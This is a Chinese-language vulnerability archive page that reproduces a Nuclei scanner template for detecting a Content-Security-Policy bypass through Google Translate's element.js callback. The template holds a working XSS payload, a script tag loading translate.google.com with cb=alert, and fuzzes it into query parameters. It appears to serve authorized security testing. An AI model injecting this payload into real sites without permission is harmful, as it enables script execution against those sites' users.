---
title: 'google-translate-csp-bypass: Content-Security-Policy Bypass - Google Translate'
cve: ''
severity: 中危
type: ''
vendor: ''
product: google translate
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/google-translate-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/zmq8rYnKvOlCWVYt5VsNLmTcKS5WbZldYK9dCNpwhXHBSM7XAZMsaFtkF8O4MT8lKR9R4NLK5jZeZXrG_TG4OrHEsjstAUxKyOP1DGpWFpwyUFDa31ZxMuOe
references:
- https://www.freshleafdigital.co.uk/blog/how-to-get-google-translate-working-with-content-security-policy
- https://stackoverflow.com/questions/55450828/csp-block-google-translate
- https://stackoverflow.com/questions/41052219/content-security-policy-translate-googleapis-com
- https://csp-evaluator.withgoogle.com/
- https://github.com/mozilla/addons/issues/2477
- https://swisskyrepo.github.io/PayloadsAllTheThings/XSS%20Injection/4%20-%20CSP%20Bypass/
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://blog.deteact.com/csp-bypass/
- https://csplite.com/csp/svc5/
---

# google-translate-csp-bypass: Content-Security-Policy Bypass - Google Translate

> 数据来源：[BiuPoC](https://poc.biu.life/ti/zmq8rYnKvOlCWVYt5VsNLmTcKS5WbZldYK9dCNpwhXHBSM7XAZMsaFtkF8O4MT8lKR9R4NLK5jZeZXrG_TG4OrHEsjstAUxKyOP1DGpWFpwyUFDa31ZxMuOe) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：google translate
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: google-translate-csp-bypass

info:
  name: Content-Security-Policy Bypass - Google Translate
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,google-translate,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "google.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: google_translate_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://translate.google.com/translate_a/element.js?cb=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "google_translate_csp_xss == true"
# digest: 490a0046304402206a3e070c829f176ee3a370ada628fa7b0df512bd98385572dabd987d41cf0d6b02206d2070370619502b235c199418a4dc3478f8c048f533d4a560da670da4efe123:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_google-translate-csp-bypass-content-security-policy-bypass-google-translate.yaml`](../../pocs/2025/2025_google-translate-csp-bypass-content-security-policy-bypass-google-translate.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/google-translate-csp-bypass.yaml
- https://www.freshleafdigital.co.uk/blog/how-to-get-google-translate-working-with-content-security-policy
- https://stackoverflow.com/questions/55450828/csp-block-google-translate
- https://stackoverflow.com/questions/41052219/content-security-policy-translate-googleapis-com
- https://csp-evaluator.withgoogle.com/
- https://github.com/mozilla/addons/issues/2477
- https://swisskyrepo.github.io/PayloadsAllTheThings/XSS%20Injection/4%20-%20CSP%20Bypass/
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://blog.deteact.com/csp-bypass/
- https://csplite.com/csp/svc5/
